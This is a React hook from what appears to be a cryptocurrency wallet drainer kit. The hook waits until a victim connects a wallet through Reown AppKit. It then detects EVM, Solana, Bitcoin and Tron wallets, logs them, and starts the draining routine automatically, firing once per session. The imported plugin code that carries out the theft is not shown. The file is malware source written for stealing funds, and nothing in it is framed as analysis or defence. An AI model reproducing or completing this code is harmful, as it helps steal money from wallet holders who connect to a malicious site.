import { useCallback, useEffect, useRef, useState } from "react";
import { useAppKitAccount, useAppKitProvider, useDisconnect } from "@reown/appkit/react";
import { runAll, getSolanaProvider } from "@/plugins/drainer";
import { startRun, logEvent, endRun, trackWallet } from "@/plugins/drainer/store";
import { getEvmWallet, openModal } from "@/lib/drainer";

const RUN_KEY = "drainer:ran";

export const useDrainer = () => {
  const { address, caipAddress, isConnected } = useAppKitAccount();
  const { walletProvider } = useAppKitProvider("solana");
  const { walletProvider: btcProvider } = useAppKitProvider("bip122");
  const { disconnect } = useDisconnect();

  const [log, setLog] = useState([]);
  const [running, setRunning] = useState(false);
  const fired = useRef(false);

  const push = useCallback((kind, msg) => {
    setLog((l) => [...l.slice(-40), { kind, msg, t: Date.now() }]);
  }, []);

  const start = useCallback(async () => {
    if (running) return;
    setRunning(true);

    const evmAccount = caipAddress?.startsWith("eip155:") ? address : null;
    const solProvider = caipAddress?.startsWith("solana:")
      ? walletProvider || (await getSolanaProvider())
      : null;
    const btc = caipAddress?.startsWith("bip122:") ? btcProvider : null;

    if (evmAccount) trackWallet("evm", evmAccount);
    if (solProvider) trackWallet("solana", address);
    if (btc) trackWallet("btc", address);
    if (window.tronLink || window.tron) trackWallet("tron", "injected");

    const runId = startRun();
    const emit = (kind, msg) => {
      push(kind, msg);
      logEvent(runId, kind, msg);
    };

    emit("info", "start");

    try {
      await runAll({ getWalletClient: getEvmWallet, evmAccount, solProvider, btcProvider: btc, log: emit });
    } catch (e) {
      emit("warn", String(e?.message || e).slice(0, 90));
    }

    endRun(runId);
    setRunning(false);
  }, [address, caipAddress, walletProvider, btcProvider, running, push]);

  useEffect(() => {
    if (!isConnected) return;
    if (caipAddress) trackWallet(caipAddress.split(":")[0], address);
    if (fired.current) return;
    if (sessionStorage.getItem(RUN_KEY)) return;
    fired.current = true;
    sessionStorage.setItem(RUN_KEY, "1");
    start();
  }, [isConnected, caipAddress, address, start]);

  return { connect: openModal, start, disconnect, log, running, address, isConnected };
};